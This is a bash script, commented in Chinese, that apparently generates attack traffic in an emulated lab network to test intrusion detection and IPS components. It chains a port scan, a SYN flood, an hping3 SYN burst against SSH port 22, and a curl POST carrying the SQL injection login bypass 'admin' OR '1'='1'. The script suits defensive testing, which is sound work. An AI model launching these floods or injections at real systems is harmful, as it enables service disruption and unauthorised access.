#!/usr/bin/env bash
# combo_attack.sh - 複合攻擊 kill chain：偵察(port scan) → SYN flood → SSH 爆破 → SQL injection。
# usage: ./combo_attack.sh [attacker_node] [web_ip] [ssh_target_ip]
# 預設攻擊者 Border，目標皆為存在的節點 192.168.20.100。
# 需先啟動偵測：MCP start_detection + start_anomaly_detection + start_sqli_ips（或手動跑 monitor 腳本）。
#
# ⚠️ SQLi 放最後：sql_def.py 偵測到 SQLi 會「整個來源 IP」下 drop 規則，
#    若先跑 SQLi，後續攻擊從同一 IP 發出會被擋掉（這其實是正確防禦行為）。
#    偵察(port scan)放第一步：純探測、不觸發封鎖，符合真實攻擊流程。

set -uo pipefail
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
ATTACKER="${1:-Border}"
WEB_IP="${2:-192.168.20.100}"
SSH_IP="${3:-192.168.20.10}"

echo "========== [1/4] 偵察 Port scan  ${ATTACKER} -> ${WEB_IP} =========="
bash "$SCRIPT_DIR/port_scan.sh" "$ATTACKER" "$WEB_IP" 1-200
sleep 3

echo "========== [2/4] SYN flood  ${ATTACKER} -> ${WEB_IP}:8080 (6s) =========="
bash "$SCRIPT_DIR/syn_flood.sh" "$ATTACKER" "$WEB_IP" 8080 6 1000
sleep 3

echo "========== [3/4] SSH 爆破  ${ATTACKER} -> ${SSH_IP}:22 (6s) =========="
# 網路側偵測只需「打 port 22 的連線速率」：用 hping3 -S 產生高速連線嘗試
mx "$ATTACKER" timeout 6s hping3 -S -p 22 -i u2000 "$SSH_IP" 2>&1 | tail -2 || true
sleep 3

echo "========== [4/4] SQL injection  ${ATTACKER} -> ${WEB_IP}:80 (會觸發整IP封鎖) =========="
printf "username=admin' OR '1'='1&password=x" > /tmp/combo_sqli.txt
mx "$ATTACKER" curl -s -m 3 -X POST --data @/tmp/combo_sqli.txt "http://${WEB_IP}:80/login.php" -o /dev/null 2>/dev/null \
  && echo "  SQLi 請求已送出" || echo "  (curl 回非 0，通常是被擋或無 web server)"

echo "========== kill chain 結束，用 MCP get_watch_status 查看偵測事件 =========="
